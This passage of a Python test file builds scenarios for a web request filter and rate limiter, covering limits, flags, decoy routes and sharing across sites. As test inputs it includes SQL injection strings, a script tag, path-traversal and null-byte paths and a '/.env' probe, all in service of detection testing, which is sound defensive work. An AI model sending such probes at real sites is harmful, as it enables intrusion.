         {"ip": "2001:db8::1"}, {"ip": "2001:0db8:0005::9"}, {"ip": "::ffff:198.51.100.7"}, {"ip": ""}])
    one("route_action", "The route's name and the action", [
        {"field": "route", "op": "equals", "value": "login"}, {"field": "action", "op": "in", "value": ["pay",
            "login"]},
        {"field": "action", "op": "equals", "value": "PAY", "ignore_case": True}],
        [{"path": "/login"}, {"path": "/"}, {"path": "/", "action": "pay"}],
        policy(routes=[{"name": "login", "path_prefix": "/login", "action": "login"}], actions={"login": {},
            "pay": {}}))

    trust = Scene("trust", "Rules on trust, with an account, with none, and when one could matter", policy(), pack(
        rule("test/low", {"field": "trust", "op": "lt", "value": 2}, weight=5),
        rule("test/none", {"field": "trust", "op": "missing"}, weight=7),
        rule("test/high", {"all": [{"field": "path", "op": "prefix", "value": "/pay"},
                                   {"field": "trust", "op": "in", "value": [4, 5]}]}, weight=9)))
    for account in (None, {}, {"email_verified": True}, {"identity_verified": True}):
        trust.decide("/pay", account=account, needs_account=True)
        trust.decide("/", account=account, needs_account=True)

    unknown = Scene("unknown", "What a rule does when nobody can say what a field holds", policy(keys={
        "card": {}, "list": {}}), pack(*[rule(f"test/r{i}", when, weight=1) for i, when in enumerate((
            {"field": "body:item", "op": "missing"}, {"not": {"field": "body:item", "op": "equals", "value": "a"}},
            {"field": "header:x-a", "op": "missing"}, {"not": {"field": "header:x-a", "op": "exists"}},
            {"field": "key:card", "op": "missing"}, {"not": {"field": "key:card", "op": "equals", "value": "a"}},
            {"any": [{"field": "key:card", "op": "missing"}, {"field": "path", "op": "prefix", "value": "/yes"}]},
            {"all": [{"field": "key:card", "op": "missing"}, {"field": "path", "op": "prefix", "value": "/yes"}]},
            {"field": "user_agent", "op": "missing"}))]))
    for given in ({}, {"path": "/yes"}, {"headers": {}, "headers_complete": False}, {"keys": {}},
        {"keys": {"card": "a"}},
                  {"keys": {"card": ["a"]}}, {"keys": {"card": ""}}, {"method": "POST", "body": "  "},
                  {"method": "POST", "body": '{"b": 1}', "headers": chrome_headers(**JSON)},
                  {"method": "POST", "body": '{"b": 1}', "headers": chrome_headers(**JSON), "body_complete": False},
                  {"method": "POST", "body": '{"item": null}', "headers": chrome_headers(**JSON)},
                  {"method": "POST", "body": "item=a&item=b", "headers": chrome_headers(**FORM)},
                  {"method": "POST", "body": "&".join(f"item={i}" for i in range(12)) + "&item=a",
                   "headers": chrome_headers(**FORM)},
                  {"method": "POST", "body": '--B\r\nContent-Disposition: form-data; name="item"\r\n\r\na\r\n--B--\r\n',
                   "headers": chrome_headers(**{"Content-Type": "multipart/form-data; boundary=B"})}):
        unknown.decide(**given)

    probe = {"field": "path", "op": "prefix", "value": "/probe"}
    states = Scene("modes_and_weights", "Shadow rules weigh nothing; a policy can weigh a rule or switch it off",
        policy(
        actions={"default": {"weights": {"test/shadow": 90}}, "heavy": {"weights": {"test/active": 100}},
                 "off": {"disabled": ["test/active", "test/shadow"]}}), pack(
            rule("test/active", probe, {"path": "/probe"}),
            rule("test/shadow", {"any": [probe, {"field": "path", "op": "equals", "value": "/quiet"}]},
                {"path": "/probe"},
                 mode="shadow")))
    for action in (None, "heavy", "off"):
        states.decide("/probe", action=action)
        states.decide("/quiet", action=action)

    shipped = [  # one request for each rule in the community pack, and one that it leaves alone
        {"path": "/items/5", "headers": chrome_headers(**{"X-HTTP-Method-Override": "DELETE"})},
        {"path": "/", "query": "XDEBUG_SESSION_START=phpstorm"}, {"path": "/search", "query": "q=XDEBUG_SESSION_START"},
        {"path": "/files/guide.pdf", "headers": chrome_headers(Range="bytes=" + ",".join(
            f"{i}-{i + 1}" for i in range(0, 300, 2)))}, {"path": "/files/guide.pdf", "headers": chrome_headers(
                Range="bytes=0-1023")}]
    fingerprint = {"fingerprint": "0b591a4460a189e4", "weight": 60, "mode": "active", "replaces": [], "origin": None}
    community = {"name": "acme", "version": "1", "extends": "oluso:community"}
    debug = {"any": [{"field": f"query:XDEBUG_{n}", "op": "exists"} for n in (
        "SESSION_START", "SESSION", "TRIGGER", "PROFILE")]}
    for name, about, data in (
            ("community", "The community pack's own rules", community),
            ("overrides", "A business's weight, mode, and off switch for shipped rules", {**community, "overrides": {
                "oluso/byte-range-flood": {"weight": 30}, "oluso/debugger-session": {"mode": "shadow"},
                "oluso/write-disguised-as-read": {"enabled": False}}}),
            ("review_pending", "A shipped rule nobody has reviewed runs in shadow", {**community, "upstream": {
                "pack": "oluso-community", "version": "2026.12.21.1",
                "reviewed": {"oluso/debugger-session": fingerprint}}}),
            ("review_outdated", "A shipped rule whose conditions changed since its review runs in shadow", {
                **community, "upstream": {"pack": "oluso-community", "version": "2026.12.21.1", "reviewed": {
                    "oluso/debugger-session": {**fingerprint, "fingerprint": "0" * 16}}}}),
            ("replaces", "A local rule that replaces a shipped one runs alone", {**community, "rules": [
                rule("acme/debugger", {"field": "query:XDEBUG_SESSION_START", "op": "exists"},
                     {"path": "/", "query": "XDEBUG_SESSION_START=1"}, weight=10,
                     replaces=["oluso/debugger-session"])]}),
            ("same_conditions", "A local rule with a shipped rule's conditions runs once", {**community, "rules": [
                rule("acme/debugger", debug, {"path": "/", "query": "XDEBUG_SESSION_START=1"}, weight=10)]}),
            ("origin", "A local rule that was shared upstream runs once", {**community, "rules": [
                rule("acme/debugger", {"field": "query:XDEBUG_SESSION", "op": "exists"},
                     {"path": "/", "query": "XDEBUG_SESSION=1"}, weight=10,
                     origin={"id": "oluso/debugger-session", "fingerprint": "0b591a4460a189e4"})]})):
        scene = Scene(name, about, policy(), data)
        for given in shipped:
            scene.decide(**given)
        found.append(scene)
    return found + [trust, unknown, states]


# Counters

def limits() -> List[Scene]:
    found = []

    def many(name: str, about: str, policy_: dict, visits, **options):
        """visits: dicts of visit() arguments, or a number of seconds to wait."""
        scene = Scene(name, about, policy_, target_salt=SALT, **options)
        for given in visits:
            if isinstance(given, (int, float)):
                scene.wait(given)
            else:
                scene.visit(**given)
        found.append(scene)
        return scene

    apps = ("Alpha", "Bravo", "Charlie", "Delta", "Echo", "Foxtrot")

    def agent(n: int) -> str:  # a client is its software and major version, so each app needs a name of its own
        return f"{apps[n]}/1.0"

    subjects = {
        "ip": [{"ip": ALICE}, {"ip": BOB}], "ip_network": [{"ip": ALICE}, {"ip": BOB}, {"ip": EVE}],
        "fingerprint": [{"ip": ALICE}, {"ip": EVE}, {"headers": {"User-Agent": agent(1)}}],
        "session": [{"headers": chrome_headers(Cookie=f"sid={s}")} for s in ("a", "b", "REDACTED")],
        "target": [{"target": "Alice"}, {"target": " \uff41lice "}, {"target": "bob"}, {}],
        "all": [{"ip": ALICE}, {"ip": EVE}], "card": [{"keys": {"card": "c1"}}, {"keys": {"card": "c2"}}, {}]}
    for by, given in subjects.items():
        many(f"by_{by}", f"A limit counted by {by}, over its window", policy(
            session_keys=["sid"], keys={"card": {}}, actions={"default": {"limits": [
                limit("cap", by, 2, 60, verdict="hold")]}}),
            given * 3 + [58] + given[:1] + [2] + given[:1])
    for by in ("ip_fingerprints", "fingerprint_ips", "target_ips", "ip_objects", "fingerprint_objects",
               "session_clients"):
        many(f"by_{by}", f"The two-part name {by}", policy(session_keys=["sid"], global_limits=[limit("cap", by, 2)]), [
            {"ip": f"203.0.113.{n % 4}", "path": f"/orders/{n % 5}", "target": f"user{n % 3}",
             "headers": {"User-Agent": agent(0 if by.startswith("fingerprint") else n % 6), "Cookie": "sid=s"}}
            for n in range(12)])

    nets = ("192.0.2.1", "198.51.100.1", "203.0.113.1", "2001:db8:1::1")
    for distinct in ("ip", "ip_network", "fingerprint", "client", "session", "target", "object", "path", "card"):
        by = {"ip": "all", "ip_network": "fingerprint"}.get(distinct, "ip")
        many(f"distinct_{distinct}", f"A limit on how many different values of {distinct} one sender uses", policy(
            session_keys=["sid"], keys={"card": {}}, actions={"default": {"limits": [
                limit("spread", by, 2, distinct=distinct)]}}), [
                {"ip": nets[n % 4] if by != "ip" else ALICE, "path": f"/orders/{n % 4}",
                 "target": f"user{n % 4}", "keys": {"card": f"c{n % 4}"},
                 "headers": {"User-Agent": agent(0 if by == "fingerprint" else n % 4),
                     "Cookie": f"sid=s{n % 4}"}} for n in (0, 0, 1, 1, 2, 3, 0)])

    many("objects", "The records a request names", policy(global_limits=[
        limit("harvest", "ip", 6, distinct="object")]), [
            {"path": "/orders/5"}, {"path": "/orders/5.json"}, {"path": "/orders/6/items/7"},
            {"path": "/orders", "query": "id=1,2,3"}, {"path": "/orders", "query": "order_id=9&userId=4"},
            {"path": "/u/0f8fad5b-d9cb-469f-a165-70867728950e"}, {"path": "/c/cus_n8f2klm9q"},
            {"path": "/graphql", "method": "POST", "headers": chrome_headers(**JSON),
             "body": '{"query": "q", "variables": {"id": 77, "name": "x"}, "account_id": "88"}'}, {"path": "/about"}])
    many("ipv6", "IPv6 addresses count by /64, and mapped IPv4 as IPv4",
        policy(global_limits=[limit("cap", "ip", 2)]), [
        {"ip": ip} for ip in ("2001:db8::1", "2001:db8::ffff:2", "2001:0DB8:0:0:1::1", "2001:db8:0:1::1",
                              "::ffff:203.0.113.10", ALICE, ALICE, "junk", "")])
    many("network_prefixes", "The size of a network block, and its flag, which a person can pass", policy(
        network_prefixes={"ipv4": 28, "ipv6": 40}, routes=[{"name": "hook", "path_prefix": "/hook", "kind": "machine"}],
        global_limits=[limit("block", "ip_network", 2, 60, verdict="block", flag_ttl=300)]), [
            {"ip": ip} for ip in ("203.0.113.1", "203.0.113.2", "203.0.113.3", "203.0.113.17", "2001:db8:100::1",
                                  "2001:db8:1ff::1", "2001:db8:1aa::1", "2001:db8:200::1", "203.0.113.4")] + [
            {"ip": "203.0.113.5", "path": "/hook"}, 70, {"ip": "203.0.113.5"}, 300, {"ip": "203.0.113.5"}],
            challenge_secret=SECRET)

    login = {"path": "/login", "method": "POST"}
    many("outcome_failure", "Failures by status, over a cap and a ratio", policy(global_limits=[
        limit("failures", "ip", 3, outcome="failure", min_failure_ratio=0.5, flag_ttl=60)]), [
            dict(login, status=s) for s in (401, 200, 200, 403, 200, 200, 422, 401, 401, 429, 401, 200)] + [70,
            dict(login)])
    many("outcome_statuses", "The statuses that count as failures and as not found", policy(
        failure_statuses=[401, 419], not_found_statuses=[404, 410], global_limits=[
            limit("failed", "ip", 2, outcome="failure"), limit("missing", "ip", 2, outcome="not_found"),
            limit("broken", "ip", 2, outcome="error")],
        actions={"form": {"failure_statuses": [200]}}), [
            {"status": s} for s in (403, 419, 401, 410, 404, 500, 503)] + [
            {"ip": BOB, "action": "form", "status": s} for s in (200, 401, 200, 302)] + [{"ip": BOB}])
    many("outcome_named", "Outcomes the app names, and what each counts as", policy(
        outcomes={"declined": "failure", "paid": "success"},
        global_limits=[limit("declines", "ip", 2, outcome="declined"), limit("failures", "ip", 4, outcome="failure"),
                       limit("missing", "ip", 1, outcome="not_found")]), [
            {"outcome": o, "status": 200} for o in ("declined", "failure", "success", "paid", "declined", "failure",
                                                    "not_found", "no-such-outcome")] + [{}])
    many("outcome_distinct", "Different accounts that fail from one address", policy(global_limits=[
        limit("spray", "ip", 3, distinct="target", outcome="failure", min_failure_ratio=0.6)]), [
            dict(login, target=f"user{n}", status=401 if n % 4 else 200) for n in range(8)])
    many("learned_keys", "A key the app learns while it answers", policy(keys={"card": {}}, outcomes={
        "declined": "failure"}, global_limits=[limit("cards", "ip", 2, distinct="card", outcome="declined")]), [
            {"path": "/pay", "method": "POST", "outcome": "declined", "status": 402, "learned": {"card": f"c{n}"}}
            for n in (1, 1, 2, 3)] + [{"path": "/pay"}])
    many("confirmed_by", "Attempts nobody confirmed, over a cap and a ratio", policy(keys={"phone": {
        "normalize": "digits"}}, outcomes={"verified": "success"}, actions={
            "send": {"limits": [limit("unverified", "ip", 3, confirmed_by="verified", min_unconfirmed_ratio=0.6)]},
            "verify": {}}), [
                {"path": "/send", "action": "send"}, {"path": "/verify", "action": "verify", "outcome": "verified"},
                *[{"path": "/send", "action": "send"} for _ in range(5)],
                *[{"path": "/verify", "action": "verify", "outcome": "verified"} for _ in range(3)],
                *[{"path": "/send", "action": "send"} for _ in range(3)]])
    many("min_distinct", "A limit that needs several senders behind it", policy(keys={"code": {}}, global_limits=[
        limit("shared", "target", 3, distinct="ip", min_distinct=3), limit("failing", "target", 3, outcome="failure",
                                                                         distinct="client", min_distinct=2)]), [
            {"target": "alice", "ip": f"203.0.113.{n % 5}", "status": 401,
             "headers": {"User-Agent": agent(n % 3)}} for n in range(9)])
    many("surge", "A surge past the usual rate of the whole endpoint", policy(
        actions={"default": {"limits": [
            limit("surge", "all", 3, 60, surge_factor=2, baseline_windows=3),
            limit("fail-surge", "all", 2, 60, outcome="failure", surge_factor=1.5, baseline_windows=2)]}}), [
            v for burst in (3, 5, 9, 2, 12) for v in [{"status": 401 if n % 2 else 200} for n in range(burst)] + [45]])
    many("spare", "Who an endpoint-wide limit spares", policy(outcomes={"paid": "success"}, global_limits=[
        limit("attack", "all", 4, outcome="failure", spare={"min_trust": 3, "within": 3600})]), [
            {"ip": ALICE, "status": 200}, *[{"ip": f"198.51.100.{n}", "status": 401} for n in range(5)], {"ip": ALICE},
            {"ip": BOB}, {"ip": BOB, "account": {"identity_verified": True}}, {"ip": BOB, "account": {}}, 3600,
            {"ip": ALICE, "status": 401}])
    many("spare_outcome", "Spared by an outcome the app named", policy(outcomes={"paid": "success"}, global_limits=[
        limit("attack", "all", 3, spare={"within": 600, "outcome": "paid"})]), [
            {"ip": ALICE, "outcome": "paid"}, {"ip": BOB, "outcome": "success"}, {"ip": EVE}, {"ip": EVE},
            {"ip": ALICE}, {"ip": BOB}])
    asset, page = {"path": "/static/app.css"}, {}
    many("assets_as_one", "Page assets count at a discount, against the same maximum as everything else", policy(
        global_limits=[limit("rate", "ip", 4, 60, assets_as_one=3)]), [
            *[asset] * 13, page, 70, *[page] * 5, asset, 70, page, page, *[asset] * 7, page, 40, page, 30, asset, page])
    # A new address for each path. Its second request trips the limit when the path counts in full.
    paths = [
        "/static/app.css", "/Photos/Trip%20One.JPG", "/img/caf%C3%A9.webp", "/site.css;jsessionid=A1", "/login%2epng",
        "/fetch/https%3A%2F%2Fcdn.example.com%2Fa.png", "/resize/filters:quality(80)/a.jpeg", "//static//a.svg",
        "/api/users.json", "/image.png/../login", "/image.png/..%2flogin", "/login/..%2fa.png", "/login.php/a.png",
        "/x.php%2fa.css", "/index.cfm/a.png", "/login;a.png", "/login;x=/a.png", "/login;%5ca.png", "/login%3fx=.png",
        "/login%253fx=.png", "/login%23.png", "/login%00.png", "/login%0a.png", "/a.png%0a", "/login%u003f.png",
        "/login%5c.png", "/login/.png", "/image.png/", "/wiki/File:Map.png", "/100%25.png", "/search.pl/a.png",
        "/x/search.py/a.png", "/cache/www.example.pl/a.css", "/cache/example.com.py/a.css", "/service.svc/a.png",
        "/fetch/https%3A%2F%2Fexample.pl%2Fa.png", "/cgi-bin/search/a.png", "/cgi-bin/www.example.pl/a.png",
        "/x.cfc/a.png", "/x.rb/a.png", "/find/a.png"]
    many("page_assets", "Which paths count as page assets, and which could be a page", policy(
        global_limits=[limit("rate", "ip", 1, 60, assets_as_one=2)]), [
            {"path": path, "ip": f"198.51.100.{n + 1}"} for n, path in enumerate(paths) for _ in range(2)])
    many("page_asset_requests", "The query changes nothing, and only a GET or a HEAD loads an asset", policy(
        global_limits=[limit("rate", "ip", 1, 60, assets_as_one=2)]), [
            {**given, "ip": f"198.51.100.{n + 1}"} for n, given in enumerate((
                {"path": "/site.css", "query": "v=2"}, {"path": "/login.php", "query": "x=.png"},
                {"path": "/a.png", "method": "HEAD"}, {"path": "/a.png", "method": "POST"},
                {"path": "/a.png", "headers": chrome_headers(**{"X-HTTP-Method-Override": "POST"})}))
            for _ in range(2)])
    many("passable", "Limits a solved challenge lifts, and ones it doesn't", policy(global_limits=[
        limit("soft", "ip", 1, passable=True), limit("firm", "ip", 3)]), [{} for _ in range(5)],
        challenge_secret=SECRET)
    many("passable_without_a_secret", "With no challenge secret nothing is passable", policy(global_limits=[
        limit("soft", "ip", 1, passable=True)]), [{} for _ in range(3)])
    many("override_to_get", "An override to GET or HEAD doesn't move a POST onto a route for readers", policy(
        routes=[{"name": "files", "path_prefix": "/files", "methods": ["GET", "HEAD"], "action": "files"},
                {"name": "writes", "path_prefix": "/files", "methods": ["POST"], "action": "writes"}],
        actions={"files": {"limits": [limit("files-rate", "ip", 1)]},
                 "writes": {"limits": [limit("writes-rate", "ip", 1)]}}),
        [{"path": "/files/a.php", **given, "ip": f"198.51.100.{n + 1}"} for n, given in enumerate((
            {}, {"method": "POST"}, {"method": "POST", "headers": chrome_headers(**{"X-HTTP-Method-Override": "GET"})},
            {"method": "POST", "headers": chrome_headers(**{"X-HTTP-Method-Override": "HEAD"})},
            {"headers": chrome_headers(**{"X-HTTP-Method-Override": "POST"})})) for _ in range(2)])
    many("override_to_a_stricter_read", "A POST with an override to GET gets a read's route when it is stricter",
         policy(routes=[{"name": "export", "path_prefix": "/export", "methods": ["GET"], "action": "export"},
                        {"name": "files", "path_prefix": "/files", "methods": ["GET", "HEAD"], "action": "files"},
                        {"name": "page", "path_prefix": "/login", "methods": ["GET"], "action": "export"},
                        {"name": "sign-in", "path_prefix": "/login", "methods": ["POST"], "action": "login"}],
                actions={"export": {"challenge_at": 30, "block_at": 60}, "files": {},
                         "login": {"limits": [limit("tries", "ip", 1)]}}),
         [{"path": path, "method": "POST", "headers": chrome_headers(**{"X-HTTP-Method-Override": "GET"}),
           "query": "q=%27", "ip": f"198.51.100.{n + 1}"} for n, path in enumerate((
               "/export/all", "/files/a.php", "/login", "/login"))])
    many("machine_routes", "A machine route's callers meet only its action's limits", policy(
        routes=[{"name": "hook", "path_prefix": "/hook", "kind": "machine", "action": "hook"}],
        actions={"hook": {"limits": [limit("hook-rate", "ip", 3)]}}, global_limits=[limit("rate", "ip", 1)]),
        [{"path": "/hook"} for _ in range(5)] + [{}, {}])
    many("people_only", "A limit for people leaves out the machine routes of its action", policy(
        routes=[{"name": "hook", "path_prefix": "/hook", "kind": "machine", "action": "enter"},
                {"name": "enter", "path_prefix": "/enter", "action": "enter"}],
        actions={"enter": {"limits": [limit("pace", "ip", 2, people_only=True), limit("rate", "ip", 6)]}}),
        [{"path": "/hook"}] * 5 + [{"path": "/enter"}] * 3 + [{"path": "/hook"}] * 2)
    return found


def flags() -> List[Scene]:
    found = []
    for by, who in (("ip", {}), ("fingerprint", {}), ("session", {"headers": chrome_headers(Cookie="sid=a")}),
                    ("card", {"keys": {"card": "c1"}})):
        for verdict in ("challenge", "hold", "block"):
            scene = Scene(f"{by}_{verdict}", f"A {verdict} flag set by a limit on {by}: who it follows, and its end",
                policy(
                session_keys=["sid"], keys={"card": {}}, actions={"pay": {"limits": [
                    limit("cap", by, 1, 10, verdict=verdict, flag_ttl=100)]}, "other": {}}), challenge_secret=SECRET)
            for _ in range(2):
                scene.visit("/pay", action="pay", **who)
            scene.wait(20)
            scene.visit("/other", action="other", **who)
            scene.visit("/pay", action="pay", ip=EVE, **who)
            scene.visit("/pay", action="pay", **{**who, "headers": {
                "User-Agent": "ExampleApp/1", **({"Cookie": "sid=a"} if by == "session" else {})}})
            scene.wait(100)
            scene.visit("/pay", action="pay", ip=EVE, **who)
            found.append(scene)

    ranking = Scene("ranking", "A weaker flag never replaces a stronger one that still runs", policy(actions={
        "a": {"limits": [limit("weak", "ip", 1, 5, flag_ttl=300, passable=True)]},
        "b": {"limits": [limit("strong", "ip", 1, 5, flag_ttl=50, verdict="block")]},
        "c": {"limits": [limit("firm", "ip", 1, 5, flag_ttl=100)]}}), challenge_secret=SECRET)
    for action in ("a", "a", "c", "c", "b", "b", "a", "a"):
        ranking.decide(action=action)
    for seconds in (10, 45, 60, 300):
        ranking.wait(seconds)
        ranking.decide()

    decoy = Scene("decoy", "A decoy flags the address mildly and the client firmly, until a second client is caught",
        policy(
        address_flag_verdict="challenge", decoy_flag_ttl=600, session_keys=["sid"],
        routes=[{"name": "trap", "path_prefix": "/trap/", "decoy": True}]), challenge_secret=SECRET)
    other = {"User-Agent": "ExampleApp/1", "Accept-Language": "en"}
    decoy.visit("/trap/", headers=chrome_headers(Cookie="sid=a; sid=b"), status=404)
    decoy.visit("/")
    decoy.visit("/", headers=other)
    decoy.visit("/", headers=chrome_headers(Cookie="sid=b"), ip=BOB)
    decoy.visit("/trap/x", headers=other)
    decoy.visit("/", headers={"User-Agent": "ExampleApp/2"})
    decoy.wait(601)
    decoy.visit("/")

    probes = Scene("probe_limit", "A sender stopped again and again for what it sends stays blocked", policy(
        probe_limit=3, probe_window=60, probe_flag_ttl=600, session_keys=["sid"]))
    sid = chrome_headers(Cookie="sid=a")
    for query in ("id=1%27+OR+1=1--", "id=%3Cscript%3E", "id=1+UNION+SELECT+1,2,3--", "id=5", "id=1;DROP+TABLE+a"):
        probes.visit("/items", query=query, headers=sid)
    probes.visit("/", ip=BOB, headers=sid)
    probes.wait(700)
    probes.visit("/", headers=sid)

    names = Scene("cgi_names", "Guessing names in /cgi-bin/ adds up when the app doesn't have them; one name asked for "
                  "again and again doesn't, nor do scripts that answer", policy(
                      address_flag_verdict="challenge", probe_flag_ttl=600, session_keys=["sid"]), target_salt=SALT)
    for n in range(5):
        names.visit(f"/cgi-bin/m/{n}/view", ip=BOB, status=404)
    for n, status in enumerate((200, 302, 401, 500, 200, 200)):
        names.visit(f"/cgi-bin/{n}.pl", ip=BOB, status=status)
    for path in ("/cgi-bin/a.cgi", "/x/cgi-bin/a.cgi", "/CGI-BIN//a.cgi;x=1", "/cgi-bin/b.cgi/c", "/cgi-bin", "/"):
        names.visit(path, headers=sid, status=404)
    names.visit("/", ip=BOB, headers=sid)
    names.visit("/", headers={"User-Agent": "ExampleApp/1"})
    for n in range(5):
        names.visit(f"/cgi-bin/{n}.pl", "POST", ip=EVE, headers={"User-Agent": "curl/8.5.0"}, status=404)
    for n in range(5):
        names.visit(f"/cgi-bin/{n}/x.css", ip="198.51.100.80", status=403)
    for n in range(5):
        names.visit(f"/cgi-bin/{n}.pl", ip="198.51.100.81", outcome="not_found")

    dead_links = []
    for verdict in ("challenge", "hold", "block"):
        scene = Scene(f"cgi_names_{verdict}", "A neighbor's dead link beside a guesser, and one dead link each, "
                      f"where an address gets a {verdict}", policy(mode="shadow", address_flag_verdict=verdict,
                                                          probe_flag_ttl=600), target_salt=SALT)
        for n in range(5):
            scene.visit(f"/cgi-bin/{n}.pl", ip=EVE, status=404)
        for person in range(2):
            scene.visit("/cgi-bin/old.pl", ip=EVE, headers={"User-Agent": f"ExampleApp/{person}"}, status=404)
        for person in range(5):
            scene.visit(f"/cgi-bin/{person}.pl", headers={"User-Agent": f"ExampleApp/{person}"}, status=404)
        for person in range(2):  # and two who guess on one address
            for n in range(4):
                scene.visit(f"/cgi-bin/{n}.pl", ip=BOB, headers={"User-Agent": f"ExampleApp/{person}"}, status=404)
            scene.visit("/", ip=BOB)
        dead_links.append(scene)

    crowd = limit("crowd", "ip", 2, 60, flag_ttl=300, passable=True)
    scan = limit("scan", "ip", 2, 60, flag_ttl=300)
    tool = limit("tool", "fingerprint", 2, 60, flag_ttl=300, verdict="block")
    outlast = []
    for name, about, first, then in (
            ("passable", "Trips that outlast a passable flag lengthen it once", "crowd", "crowd"),
            ("firm", "Trips that outlast a flag nobody can pass leave its length alone", "scan", "scan"),
            ("client", "Trips that outlast a client's block leave its length alone", "tool", "tool"),
            ("crowd_then_firm", "A flag nobody can pass keeps its length beside a longer one people can pass, and "
             "neither ends the other", "crowd", "scan")):
        scene = Scene(f"outlast_{name}", about, policy(mode="shadow", actions={
            rule["name"]: {"limits": [rule]} for rule in (crowd, scan, tool)}), challenge_secret=SECRET)
        for _ in range(70):  # 20 minutes and more: past the flag's length, and past the length it grows to
            scene.decide(action=first)
            scene.wait(18)
        for _ in range(5):
            scene.decide(action=then)
        for seconds in (290, 20, 900, 3700, 15000):
            scene.wait(seconds)
            scene.decide()
        for _ in range(3):  # back within the day: another strike
            scene.decide(action=then)
        outlast.append(scene)

    neighbor = {"User-Agent": "ExampleApp/3", "Accept-Language": "en"}
    for verdict in ("challenge", "hold", "block"):
        for tools in (1, 2):
            probing = Scene(f"outlast_probes_{verdict}_{tools}", f"Attacks from {tools} that outlast their flag, where "
                            f"an address gets a {verdict}", policy(
                                probe_limit=2, probe_window=400, probe_flag_ttl=300, address_flag_verdict=verdict,
                                repeat_flags={"factor": 3, "max_ttl": 2000}), challenge_secret=SECRET)
            for i in range(24):
                probing.visit("/items", query="id=1%27+OR+1=1--", status=400,
                              headers=other if i % 2 and tools == 2 else None)
                probing.wait(90)
            for seconds in (100, 150, 600, 300, 700, 500):  # what the sender and a neighbor get as the flags end
                probing.wait(seconds)
                probing.visit("/")
                probing.visit("/", headers=neighbor)
            for _ in range(2):  # back within the day: another strike
                probing.visit("/items", query="id=1%27+OR+1=1--", status=400)
            probing.wait(1000)
            probing.visit("/", headers=neighbor)
            outlast.append(probing)


    error = Scene("error_probe", "A probe the app answers with a server error flags its sender", policy(
        mode="shadow", probe_flag_ttl=600, session_keys=["sid"]))
    error.visit("/items", query="id=5", status=500)
    error.visit("/items")
    error.visit("/items", query="id=5%27", status=500, headers=sid)
    error.visit("/items", headers=sid)
    error.visit("/items", ip=BOB, headers=sid)

    sites = [{"policy": policy(mode=mode, caught_elsewhere={"verdict": verdict, "ttl": 3600}, routes=[
        {"name": "home", "hosts": [host], "path_prefix": "/"}]), "store": 0} for host, mode, verdict in (
            ("shop.example.com", "enforce", "challenge"), ("pay.example.com", "enforce", "hold"),
            ("trial.example.com", "shadow", "challenge"))]
    hosts = ("shop.example.com", "pay.example.com", "trial.example.com")
    shared = Scene("caught_elsewhere", "An address caught on one site meets a verdict on the others; a trial's catches "
                                       "count only for other trials", engines=sites)
    for ip, caught in ((ALICE, 0), (EVE, 2)):
        shared.visit("/.env", host=hosts[caught], engine=caught, ip=ip, status=404, query="id=1%27+OR+1=1--")
        for index, host in enumerate(hosts):
            shared.visit("/", host=host, engine=index, ip=ip)
    shared.visit("/", host=hosts[1], engine=1, ip=BOB, headers={"User-Agent": "curl/8.5.0"})
    shared.wait(3601)
    for index, host in enumerate(hosts):
        shared.visit("/", host=host, engine=index)

    # As when each site is a Worker or a service of its own, with its own policy, and they share one store.
    services = ("shop.example.com", "pay.example.com", "blog.example.com")
    apart = Scene("one_store_many_services", "Services with a policy each and one store share what they catch, and "
                                             "keep their own counts and flags", engines=[
        {"policy": policy(version=f"service-{index}", mode="shadow", hosts=[host], caught_elsewhere={},
                          session_keys=["sid"], routes=[{"name": "old-admin", "path_prefix": "/admin-old",
                                                         "decoy": True}],
                          global_limits=[limit("busy", "ip", 3, flag_ttl=60)]), "store": 0,
         "options": {"target_salt": SALT}} for index, host in enumerate(services)])
    for index, host in enumerate(services):  # one person uses every site, and no site sees too many requests
        for _ in range(3):
            apart.visit("/", host=host, engine=index, headers=sid)
    apart.visit("/admin-old", host=services[0], engine=0, ip=EVE, status=404)
    for index, host in enumerate(services):
        apart.visit("/", host=host, engine=index, ip=EVE)
        apart.visit("/orders/7", host=host, engine=index, ip=BOB)
    apart.visit("/", host=services[1], engine=1, headers=sid)  # one too many on this site, which the others now know
    apart.visit("/", host=services[2], engine=2, headers=sid)

    # Bob, Eve, and Alice each trip limits on the shop. Only what says more than "busy" follows them to the other site.
    busy = Scene("caught_elsewhere_busy", "A passable limit that counts requests and flags nobody else at the address "
                                          "stays on its own site, and every other stop is shared", engines=[
        {"policy": policy(version=f"busy-{index}", hosts=[host], caught_elsewhere={}, session_keys=["sid"], actions={
            rule["name"]: {"limits": [rule]} for rule in (
                limit("pace", "ip", 2, 10, passable=True),
                limit("session-pace", "session", 2, 10, flag_ttl=60, passable=True),
                limit("burst", "ip", 2, 10, flag_ttl=60, passable=True),
                limit("refused", "ip", 2, 10, outcome="failure", passable=True))}), "store": 0,
         "options": {"challenge_secret": SECRET}} for index, host in enumerate(services[:2])])
    for ip, actions in ((BOB, ("pace", "session-pace")), (EVE, ("pace", "burst")), (ALICE, ("refused",))):
        for action in actions:
            for _ in range(3):
                busy.visit("/", host=services[0], engine=0, ip=ip, headers=sid, action=action, status=401)
            busy.visit("/", host=services[0], engine=0, ip=ip, headers=sid)
            busy.visit("/", host=services[1], engine=1, ip=ip)
            busy.wait(20)
    # An attack in a session that carries such a flag is still shared.
    for _ in range(3):
        busy.visit("/", host=services[0], engine=0, ip="192.0.2.7", headers=sid, action="session-pace")
    busy.visit("/items", host=services[0], engine=0, ip="192.0.2.7", headers=sid, query="id=1%27+OR+1=1--")
    busy.visit("/", host=services[1], engine=1, ip="192.0.2.7")

    accounts = Scene("caught_elsewhere_accounts", "A passable limit that counts distinct accounts says more than busy, "
                                                  "so the other site hears of it", engines=[
        {"policy": policy(version=f"accounts-{index}", hosts=[host], caught_elsewhere={}, actions={
            "default": {"limits": [limit("accounts", "ip", 2, 600, passable=True, distinct="target")]}}), "store": 0,
         "options": {"challenge_secret": SECRET, "target_salt": SALT}} for index, host in enumerate(services[:2])])
    for n in range(3):
        accounts.visit("/", host=services[0], engine=0, ip=BOB, target=f"p{n}@example.com", status=401)
    accounts.visit("/", host=services[1], engine=1, ip=BOB)

    saves = []
    for name, passable in (("passable", True), ("firm", False)):
        editor = Scene(f"probes_under_a_{name}_flag", "Saves that each stay under the challenge line " + (
            "aren't probes because of a flag people can pass" if passable else
            "are probes while a flag nobody can pass is on"), policy(
                session_keys=["sid"], address_flag_verdict="challenge", url_probe_limit=2, actions={
                    "default": {"weights": {"injection_probe": 20}},
                    "busy": {"limits": [limit("crowd", "ip", 1, 60, flag_ttl=300, passable=passable)]}}),
            challenge_secret=SECRET)
        for _ in range(2):
            editor.decide(action="busy")
        for _ in range(4):
